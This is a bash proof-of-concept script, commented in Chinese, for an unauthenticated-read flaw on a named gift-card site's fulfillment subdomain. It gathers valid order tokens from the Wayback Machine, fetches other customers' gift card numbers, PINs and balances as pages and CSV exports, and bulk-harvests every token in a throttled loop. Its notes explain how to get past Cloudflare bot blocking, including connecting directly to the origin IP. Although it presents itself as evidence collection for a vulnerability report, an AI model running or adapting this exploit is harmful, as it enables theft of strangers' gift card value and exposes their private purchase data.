#!/bin/bash
# CardCookie fulfillment access-token 未授权读取（broken access control / CWE-306）
# 判据：无 Cookie 请求 200 且正文出现 GIFT CARD NUMBER / PIN / Current Balance；
#       CSV 端点 200 + Content-Type: text/csv + Content-Disposition: attachment。
# 仅采集访问控制失效证据；他人订单兑换凭证不得作为交付物使用。

TARGET_HOST="fulfillment.cardcookie.com"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"

## 1) 取 token：Wayback CDX 公开归档（无需接触目标站点即可获得有效 token 列表）
curl -s "https://web.archive.org/cdx/search/cdx?url=cardcookie.com&matchType=domain&output=json&collapse=urlkey" \
  | grep -oE "/fulfillment/(csv/)?[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}" \
  | sed -E 's#.*/##' | sort -u > tokens.txt
wc -l tokens.txt          # 一次归档抓取可见 28 个不同 token

## 2) 单 token 未授权读取（无 Cookie / 无 Authorization）
TOKEN=$(head -1 tokens.txt)
curl -s -D headers.txt -o order.html -A "$UA" \
  "https://$TARGET_HOST/fulfillment/$TOKEN"
# 期望：HTTP/2 200, content-type: text/html;charset=utf-8, cf-cache-status: DYNAMIC
# 正文：<title>CardCookie Fulfillment</title>
#      "GIFT CARD NUMBER: <卡号>"  "PIN: <PIN>"  "Current Balance $<金额>"
#      内嵌 EDN（订单状态）：["~:route","~:web/fulfillment","~:order",{"~:id","<uuid>","~:state","sold"}]
grep -aoE 'GIFT CARD NUMBER|PIN:|Current Balance' order.html | sort | uniq -c

## 3) 同 token 的机器可读批量导出（CSV / Excel 可直接解析）
curl -s -D csv_headers.txt -o order.csv -A "$UA" \
  "https://$TARGET_HOST/fulfillment/csv/$TOKEN"
# 期望：HTTP/1.1 200, Content-Type: text/csv,
#       Content-Disposition: attachment; filename=Order#<id>.csv
# 表头：Brand,Balance,Price,Discount,Number,Pin,Market
head -3 order.csv

## 4) 负控：证明泄漏面专属 fulfillment token，而非订单号寻址的通用越权
curl -s -o /dev/null -w '%{http_code}\n' -A "$UA" \
  "https://cardcookie.com/order-confirmation?order-id=<ORDER_UUID>&add-payment-info=true"
# 期望：返回 "You are not authorized to view this order"

## 5) 批量（只读、降速，避免 CF Bot Management 403 challenge）
while read -r T; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -A "$UA" \
         "https://$TARGET_HOST/fulfillment/csv/$T")
  echo "$code $T"
  sleep 4
done < tokens.txt

# ------------------------------------------------------------------
# 前置条件
#   - 无需账号/Cookie/会话；只需一个有效 token。来源：Wayback CDX、搜索引擎缓存、
#     浏览器历史、Referer、订单确认邮件转发。
#   - token 为 UUIDv4，不可枚举/爆破，问题是"一次性凭据长期有效 + 会外泄"。
# 判据
#   - 200 + 明文卡号/PIN/余额 => 未授权读取成立；CSV 200 可机器化采集。
#   - EDN 中 "~:state":"sold" 表示该单已售出（即他人订单）。
# 常见失败原因
#   - 连续请求被 Cloudflare Bot Management 转 403 challenge：单发、间隔 ≥3-4s，
#     或 curl --http1.1 --tlsv1.2，或 --resolve <host>:443:<源站IP> 直连。
#   - 只测 order-confirmation?order-id= 得到 not authorized 就收工 —— 那是另一条路由，
#     未授权面在 fulfillment 子域。
#   - 用已失效/被轮换的旧 token 得到 404：换 tokens.txt 里其他 token 复测。